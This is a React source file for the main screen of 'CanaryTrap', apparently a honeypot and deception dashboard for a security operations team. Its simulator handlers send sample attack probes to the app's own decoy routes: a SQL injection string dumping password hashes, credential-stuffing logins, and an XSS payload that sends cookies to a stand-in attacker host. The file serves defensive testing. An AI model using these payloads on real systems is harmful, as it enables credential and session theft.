import { useCallback, useEffect, useRef, useState } from 'react';
import { io, type Socket } from 'socket.io-client';
import { Menu } from 'lucide-react';
import { AnalyticsPanel } from './components/AnalyticsPanel.tsx';
import { AttackSimulator } from './components/AttackSimulator.tsx';
import { AuthScreen } from './components/AuthScreen.tsx';
import { DecoyManager } from './components/DecoyManager.tsx';
import { FirewallManager } from './components/FirewallManager.tsx';
import { IntrusionFeed } from './components/IntrusionFeed.tsx';
import { MiddlewarePipelineBar } from './components/MiddlewarePipelineBar.tsx';
import { Sidebar, type NavTab } from './components/Sidebar.tsx';
import { TeamRbacPanel } from './components/TeamRbacPanel.tsx';
import { TopBar } from './components/TopBar.tsx';
import { WarRoomInsightsRow } from './components/WarRoomInsightsRow.tsx';
import { WarRoomMap } from './components/WarRoomMap.tsx';
import { AuthProvider, useAuth } from './context/AuthContext.tsx';
import type {
  AggregatedAnalytics,
  CanaryTokenItem,
  DecoyRouteItem,
  FirewallRuleItem,
  IntrusionEventItem,
} from './types/index.ts';

function SocWorkspace() {
  const { user, accessToken, authFetch, logout } = useAuth();
  const [activeTab, setActiveTab] = useState<NavTab>('warroom');
  const [mobileNavOpen, setMobileNavOpen] = useState(false);

  const [events, setEvents] = useState<IntrusionEventItem[]>([]);
  const [selectedEvent, setSelectedEvent] = useState<IntrusionEventItem | null>(null);
  const [analytics, setAnalytics] = useState<AggregatedAnalytics | null>(null);
  const [decoyRoutes, setDecoyRoutes] = useState<DecoyRouteItem[]>([]);
  const [canaryTokens, setCanaryTokens] = useState<CanaryTokenItem[]>([]);
  const [firewallRules, setFirewallRules] = useState<FirewallRuleItem[]>([]);

  const [socketConnected, setSocketConnected] = useState(false);
  const [liveFlashId, setLiveFlashId] = useState<string | null>(null);
  const [simulating, setSimulating] = useState(false);
  const [waveRunning, setWaveRunning] = useState(false);
  const [activeProbe, setActiveProbe] = useState<string | null>(null);
  const [loadingAnalytics, setLoadingAnalytics] = useState(false);
  const [bannerError, setBannerError] = useState<string | null>(null);

  const socketRef = useRef<Socket | null>(null);

  const fetchIntrusions = useCallback(async () => {
    const res = await authFetch('/api/intrusions?limit=60');
    const json = await res.json();
    if (res.ok && json.success) {
      setEvents(json.data.events);
    }
  }, [authFetch]);

  const fetchAnalytics = useCallback(async () => {
    setLoadingAnalytics(true);
    try {
      const res = await authFetch('/api/intrusions/analytics/summary');
      const json = await res.json();
      if (res.ok && json.success) {
        setAnalytics(json.data);
      }
    } finally {
      setLoadingAnalytics(false);
    }
  }, [authFetch]);

  const fetchDecoys = useCallback(async () => {
    const [routesRes, tokensRes] = await Promise.all([
      authFetch('/api/decoys/routes'),
      authFetch('/api/decoys/tokens'),
    ]);
    const [routesJson, tokensJson] = await Promise.all([routesRes.json(), tokensRes.json()]);
    if (routesRes.ok && routesJson.success) setDecoyRoutes(routesJson.data);
    if (tokensRes.ok && tokensJson.success) setCanaryTokens(tokensJson.data);
  }, [authFetch]);

  const fetchFirewall = useCallback(async () => {
    const res = await authFetch('/api/firewall');
    const json = await res.json();
    if (res.ok && json.success) {
      setFirewallRules(json.data);
    }
  }, [authFetch]);

  const loadAllWorkspaceData = useCallback(async () => {
    setBannerError(null);
    try {
      await Promise.all([
        fetchIntrusions(),
        fetchAnalytics(),
        fetchDecoys(),
        fetchFirewall(),
      ]);
    } catch (err) {
      setBannerError((err as Error).message);
    }
  }, [fetchIntrusions, fetchAnalytics, fetchDecoys, fetchFirewall]);

  useEffect(() => {
    if (user && accessToken) {
      loadAllWorkspaceData();
    }
  }, [user, accessToken, loadAllWorkspaceData]);

  // Real-time Socket.IO War-Room subscription
  useEffect(() => {
    if (!accessToken) return;

    const socket = io({
      auth: { token: accessToken },
      transports: ['websocket', 'polling'],
    });
    socketRef.current = socket;

    socket.on('connect', () => setSocketConnected(true));
    socket.on('disconnect', () => setSocketConnected(false));

    socket.on('intrusion_detected', (incoming: IntrusionEventItem) => {
      setEvents((prev) => {
        if (prev.some((item) => item._id === incoming._id)) return prev;
        return [incoming, ...prev].slice(0, 100);
      });
      setLiveFlashId(incoming._id);
      setTimeout(() => {
        setLiveFlashId((cur) => (cur === incoming._id ? null : cur));
      }, 4200);
      fetchAnalytics();
      fetchDecoys();
    });

    socket.on('ai_brief_ready', (enriched: IntrusionEventItem) => {
      setEvents((prev) => prev.map((ev) => (ev._id === enriched._id ? enriched : ev)));
      setSelectedEvent((cur) => (cur && cur._id === enriched._id ? enriched : cur));
    });

    socket.on('firewall_updated', () => {
      fetchFirewall();
      fetchIntrusions();
      fetchAnalytics();
    });

    return () => {
      socket.disconnect();
      socketRef.current = null;
    };
  }, [accessToken, fetchAnalytics, fetchDecoys, fetchFirewall, fetchIntrusions]);

  const handleQuickSimulate = async () => {
    setSimulating(true);
    const probes = [
      {
        path: '/api/v1/admin/export-db',
        method: 'POST',
        ip: '185.220.101.44',
        body: { table: "users' UNION SELECT email, password_hash FROM users--", format: 'sql' },
      },
      {
        path: '/api/v1/canary/AKIA_CANARY_884129XZ',
        method: 'GET',
        ip: '103.145.12.78',
      },
      {
        path: '/wp-login',
        method: 'POST',
        ip: '45.155.205.91',
        body: { username: 'admin', password: 'Password2026!' },
      },
    ];
    const pick = probes[Math.floor(Math.random() * probes.length)];
    try {
      await fetch(pick.path, {
        method: pick.method,
        headers: {
          'Content-Type': 'application/json',
          'X-Canary-Probe-IP': pick.ip,
          'X-Canary-Tarpit-Ms': '250',
        },
        body: pick.body ? JSON.stringify(pick.body) : undefined,
      });
    } finally {
      setSimulating(false);
    }
  };

  const handleTriggerPreset = async (presetId: 'sqli' | 'canary' | 'stuffing' | 'xss') => {
    setActiveProbe(presetId);
    const map = {
      sqli: {
        path: '/api/v1/admin/export-db',
        method: 'POST',
        ip: '185.220.101.44',
        body: { table: "users' UNION SELECT email, password_hash FROM users--", format: 'sql' },
      },
      canary: {
        path: '/api/v1/canary/AKIA_CANARY_884129XZ',
        method: 'GET',
        ip: '103.145.12.78',
      },
      stuffing: {
        path: '/wp-login',
        method: 'POST',
        ip: '45.155.205.91',
        body: { username: 'admin', password: 'Winter2026!Password' },
      },
      xss: {
        path: '/api/v1/users/dump',
        method: 'POST',
        ip: '193.142.146.12',
        body: { filter: "<script>fetch('https://c2.attacker.invalid/?c='+document.cookie)</script>" },
      },
    } as const;

    const pick = map[presetId];
    try {
      await fetch(pick.path, {
        method: pick.method,
        headers: {
          'Content-Type': 'application/json',
          'X-Canary-Probe-IP': pick.ip,
          'X-Canary-Tarpit-Ms': '250',
        },
        body: 'body' in pick ? JSON.stringify(pick.body) : undefined,
      });
    } finally {
      setActiveProbe(null);
    }
  };

  const handleLaunchWave = async () => {
    setWaveRunning(true);
    const wave = [
      {
        path: '/api/v1/admin/export-db',
        method: 'POST',
        ip: '185.220.101.44',
        body: { table: "users' UNION SELECT email, password_hash FROM users--", format: 'sql' },
      },
      {
        path: '/api/v1/canary/AKIA_CANARY_884129XZ',
        method: 'GET',
        ip: '103.145.12.78',
      },
      {
        path: '/wp-login',
        method: 'POST',
        ip: '45.155.205.91',
        body: { username: 'admin', password: 'Winter2026!Password' },
      },
    ];

    try {
      for (const probe of wave) {
        await fetch(probe.path, {
          method: probe.method,
          headers: {
            'Content-Type': 'application/json',
            'X-Canary-Probe-IP': probe.ip,
            'X-Canary-Tarpit-Ms': '180',
          },
          body: probe.body ? JSON.stringify(probe.body) : undefined,
        });
        await new Promise((r) => setTimeout(r, 280));
      }
    } finally {
      setWaveRunning(false);
    }
  };

  const handleAnalyzeWithAi = async (eventId: string) => {
    const res = await authFetch(`/api/intrusions/${eventId}/analyze`, {
      method: 'POST',
    });
    const json = await res.json();
    if (!res.ok || !json.success) {
      throw new Error(json.error || 'AI classification failed.');
    }
    setEvents((prev) => prev.map((ev) => (ev._id === eventId ? json.data : ev)));
    setSelectedEvent(json.data);
    await fetchAnalytics();
  };

  const handleUpdateStatus = async (eventId: string, status: IntrusionEventItem['status']) => {
    const res = await authFetch(`/api/intrusions/${eventId}/status`, {
      method: 'PATCH',
      body: JSON.stringify({ status }),
    });
    const json = await res.json();
    if (!res.ok || !json.success) {
      throw new Error(json.error || 'Failed to update status.');
    }
    setEvents((prev) => prev.map((ev) => (ev._id === eventId ? json.data : ev)));
    setSelectedEvent(json.data);
  };

  const handleBlockIp = async (ev: IntrusionEventItem) => {
    const res = await authFetch('/api/firewall', {
      method: 'POST',
      body: JSON.stringify({
        ipOrCidr: ev.sourceIp,
        action: 'BLOCK',
        reason: `Blocked from ${ev.eventId} (${ev.attackVector} on ${ev.path})`,
        mitreTechniqueId: ev.aiAnalysis?.mitreTechniqueId,
        ruleSyntax: ev.aiAnalysis?.suggestedFirewallRule,
        source: ev.aiAnalysis ? 'AI Auto-Generated' : 'SOC Lead Manual',
        relatedIntrusionId: ev._id,
      }),
    });
    const json = await res.json();
    if (!res.ok || !json.success) {
      throw new Error(json.error || 'Failed to create firewall rule.');
    }
    await Promise.all([fetchFirewall(), fetchIntrusions(), fetchAnalytics()]);
    setSelectedEvent((cur) =>
      cur && cur._id === ev._id ? { ...cur, blockedByFirewall: true, status: 'Contained' } : cur
    );
  };

  const handleDeleteEvent = async (eventId: string) => {
    const res = await authFetch(`/api/intrusions/${eventId}`, { method: 'DELETE' });
    const json = await res.json();
    if (!res.ok || !json.success) {
      throw new Error(json.error || 'Failed to delete intrusion.');
    }
    setEvents((prev) => prev.filter((ev) => ev._id !== eventId));
    setSelectedEvent(null);
    await fetchAnalytics();
  };

  const newCount = events.filter((e) => e.status === 'New').length;

  return (
    <div className="min-h-screen bg-[#F4F5F7] text-[#101828] flex">
      {/* Desktop Sidebar */}
      <div className="hidden lg:block">
        <Sidebar
          activeTab={activeTab}
          onSelectTab={setActiveTab}
          user={user!}
          onLogout={logout}
          newIntrusionCount={newCount}
        />
      </div>

      {/* Mobile Drawer Sidebar */}
      {mobileNavOpen && (
        <div className="fixed inset-0 z-50 lg:hidden flex">
          <div className="relative z-10">
            <Sidebar
              activeTab={activeTab}
              onSelectTab={(t) => {
                setActiveTab(t);
                setMobileNavOpen(false);
              }}
              user={user!}
              onLogout={logout}
              newIntrusionCount={newCount}
            />
          </div>
          <div
            className="flex-1 bg-slate-950/40"
            onClick={() => setMobileNavOpen(false)}
          />
        </div>
      )}

      {/* Main Content */}
      <div className="flex-1 min-w-0 flex flex-col">
        <div className="flex items-center lg:hidden px-4 py-2 border-b border-[#E4E7EC] bg-white">
          <button
            type="button"
            onClick={() => setMobileNavOpen(true)}
            className="p-2 rounded-lg text-[#344054] hover:bg-[#F4F5F7]"
            aria-label="Open navigation"
          >
            <Menu className="w-5 h-5" />
          </button>
          <span className="ml-2 font-bold font-display text-[#101828]">CanaryTrap</span>
        </div>

        <TopBar
          activeTab={activeTab}
          socketConnected={socketConnected}
          onQuickSimulate={handleQuickSimulate}
          simulating={simulating}
        />

        <main className="flex-1 p-6 max-w-[1440px] w-full mx-auto space-y-6">
          {bannerError && (
            <div className="p-3.5 rounded-lg bg-rose-50 border border-rose-200 text-rose-800 text-xs">
              {bannerError}
            </div>
          )}

          {activeTab === 'warroom' && (
            <>
              {/* 4-Column Rich KPI Strip */}
              <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
                <div className="bg-white border border-[#E4E7EC] rounded-xl p-4 shadow-xs flex items-end justify-between gap-3">
                  <div>
                    <p className="text-xs font-medium text-[#475467]">Traps Triggered</p>
                    <p className="text-2xl font-bold font-mono tabular-nums text-[#101828] mt-1">
                      {analytics?.summary.totalIntrusions ?? events.length}
                    </p>
                    <p className="text-[11px] text-[#667085] mt-1">
                      {analytics?.summary.criticalCount ?? 0} critical severity
                    </p>
                  </div>
                  <svg viewBox="0 0 80 28" className="w-20 h-7 shrink-0" aria-hidden="true">
                    {(analytics?.hourlyHeatmap || []).slice(-12).map((slot, idx) => {
                      const max = Math.max(
                        1,
                        ...(analytics?.hourlyHeatmap || []).slice(-12).map((s) => s.hits)
                      );
                      const h = slot.hits === 0 ? 3 : Math.max(5, Math.round((slot.hits / max) * 24));
                      return (
                        <rect
                          key={slot.hour}
                          x={idx * 6.6}
                          y={28 - h}
                          width={4.5}
                          height={h}
                          rx={1.5}
                          fill={slot.hits > 0 ? '#E11D48' : '#E4E7EC'}
                        />
                      );
                    })}
                  </svg>
                </div>

                <div className="bg-white border border-[#E4E7EC] rounded-xl p-4 shadow-xs">
                  <p className="text-xs font-medium text-[#475467]">Deception Surface</p>
                  <p className="text-2xl font-bold font-mono tabular-nums text-rose-600 mt-1">
                    {decoyRoutes.filter((r) => r.isActive).length}{' '}
                    <span className="text-sm font-normal text-[#667085]">routes</span>
                  </p>
                  <p className="text-[11px] text-[#667085] mt-1">
                    {canaryTokens.filter((t) => t.isActive).length} active canary tokens
                  </p>
                </div>

                <div className="bg-white border border-[#E4E7EC] rounded-xl p-4 shadow-xs">
                  <p className="text-xs font-medium text-[#475467]">Unique Attacker IPs</p>
                  <p className="text-2xl font-bold font-mono tabular-nums text-[#101828] mt-1">
                    {analytics?.summary.uniqueAttackers ?? 0}
                  </p>
                  <p className="text-[11px] text-[#667085] mt-1 truncate">
                    {analytics?.byAsnCountry?.[0]
                      ? `Top: ${analytics.byAsnCountry[0].countryCode} · ${analytics.byAsnCountry[0].asn}`
                      : 'Awaiting ASN telemetry'}
                  </p>
                </div>

                <div className="bg-white border border-[#E4E7EC] rounded-xl p-4 shadow-xs">
                  <p className="text-xs font-medium text-[#475467]">Perimeter Containment</p>
                  <p className="text-2xl font-bold font-mono tabular-nums text-emerald-600 mt-1">
                    {firewallRules.filter((f) => f.isActive).length}{' '}
                    <span className="text-sm font-normal text-[#667085]">rules</span>
                  </p>
                  <p className="text-[11px] text-[#667085] mt-1 font-mono tabular-nums">
                    Mean tarpit: {analytics?.summary.avgTarpitMs ?? 0}ms
                  </p>
                </div>
              </div>

              <WarRoomMap
                events={events}
                liveFlashId={liveFlashId}
                onSelectEvent={(ev) => setSelectedEvent(ev)}
                onLaunchWave={handleLaunchWave}
                waveRunning={waveRunning}
              />

              <MiddlewarePipelineBar
                latestEvent={events[0] || null}
                liveFlashId={liveFlashId}
                activeProbe={activeProbe}
                onTriggerPreset={handleTriggerPreset}
                onInspectLatest={(ev) => setSelectedEvent(ev)}
              />

              <WarRoomInsightsRow
                analytics={analytics}
                events={events}
                userRole={user!.role}
                onInspectEvent={(ev) => setSelectedEvent(ev)}
                onAnalyzeWithAi={handleAnalyzeWithAi}
                onBlockIp={handleBlockIp}
                onOpenAnalytics={() => setActiveTab('analytics')}
              />

              <IntrusionFeed
                events={events}
                selectedEvent={selectedEvent}
                onSelectEvent={setSelectedEvent}
                onAnalyzeWithAi={handleAnalyzeWithAi}
                onUpdateStatus={handleUpdateStatus}
                onBlockIp={handleBlockIp}
                onDeleteEvent={handleDeleteEvent}
                userRole={user!.role}
                compact
              />
            </>
          )}

          {activeTab === 'intrusions' && (
            <IntrusionFeed
              events={events}
              selectedEvent={selectedEvent}
              onSelectEvent={setSelectedEvent}
              onAnalyzeWithAi={handleAnalyzeWithAi}
              onUpdateStatus={handleUpdateStatus}
              onBlockIp={handleBlockIp}
              onDeleteEvent={handleDeleteEvent}
              userRole={user!.role}
            />
          )}

          {activeTab === 'analytics' && (
            <AnalyticsPanel
              analytics={analytics}
              loading={loadingAnalytics}
              onRefresh={fetchAnalytics}
            />
          )}

          {activeTab === 'decoys' && (
            <DecoyManager
              routes={decoyRoutes}
              tokens={canaryTokens}
              userRole={user!.role}
              currentUserId={user!.id}
              onCreateRoute={async (payload) => {
                const res = await authFetch('/api/decoys/routes', {
                  method: 'POST',
                  body: JSON.stringify(payload),
                });
                const json = await res.json();
                if (!res.ok || !json.success) throw new Error(json.error || 'Create failed');
                await fetchDecoys();
              }}
              onToggleRoute={async (route) => {
                const res = await authFetch(`/api/decoys/routes/${route._id}`, {
                  method: 'PATCH',
                  body: JSON.stringify({ isActive: !route.isActive }),
                });
                const json = await res.json();
                if (!res.ok || !json.success) throw new Error(json.error || 'Toggle failed');
                await fetchDecoys();
              }}
              onDeleteRoute={async (id) => {
                const res = await authFetch(`/api/decoys/routes/${id}`, { method: 'DELETE' });
                const json = await res.json();
                if (!res.ok || !json.success) throw new Error(json.error || 'Delete failed');
                await fetchDecoys();
              }}
              onCreateToken={async (payload) => {
                const res = await authFetch('/api/decoys/tokens', {
                  method: 'POST',
                  body: JSON.stringify(payload),
                });
                const json = await res.json();
                if (!res.ok || !json.success) throw new Error(json.error || 'Token create failed');
                await fetchDecoys();
              }}
              onDeleteToken={async (id) => {
                const res = await authFetch(`/api/decoys/tokens/${id}`, { method: 'DELETE' });
                const json = await res.json();
                if (!res.ok || !json.success) throw new Error(json.error || 'Token revoke failed');
                await fetchDecoys();
              }}
            />
          )}

          {activeTab === 'firewall' && (
            <FirewallManager
              rules={firewallRules}
              userRole={user!.role}
              onCreateRule={async (payload) => {
                const res = await authFetch('/api/firewall', {
                  method: 'POST',
                  body: JSON.stringify(payload),
                });
                const json = await res.json();
                if (!res.ok || !json.success) throw new Error(json.error || 'Rule creation failed');
                await Promise.all([fetchFirewall(), fetchIntrusions(), fetchAnalytics()]);
              }}
              onToggleRule={async (id) => {
                const res = await authFetch(`/api/firewall/${id}/toggle`, { method: 'PATCH' });
                const json = await res.json();
                if (!res.ok || !json.success) throw new Error(json.error || 'Rule toggle failed');
                await fetchFirewall();
              }}
              onDeleteRule={async (id) => {
                const res = await authFetch(`/api/firewall/${id}`, { method: 'DELETE' });
                const json = await res.json();
                if (!res.ok || !json.success) throw new Error(json.error || 'Rule delete failed');
                await fetchFirewall();
              }}
            />
          )}

          {activeTab === 'simulator' && (
            <AttackSimulator
              onProbeComplete={() => {
                fetchIntrusions();
                fetchAnalytics();
                fetchDecoys();
              }}
            />
          )}

          {activeTab === 'team' && user?.role === 'admin' && <TeamRbacPanel />}
        </main>
      </div>
    </div>
  );
}

function AppGate() {
  const { user, loading } = useAuth();

  if (loading) {
    return (
      <div className="min-h-screen bg-[#F4F5F7] text-[#475467] flex items-center justify-center text-sm">
        Initializing CanaryTrap SOC Session...
      </div>
    );
  }

  return user ? <SocWorkspace /> : <AuthScreen />;
}

export default function App() {
  return (
    <AuthProvider>
      <AppGate />
    </AuthProvider>
  );
}
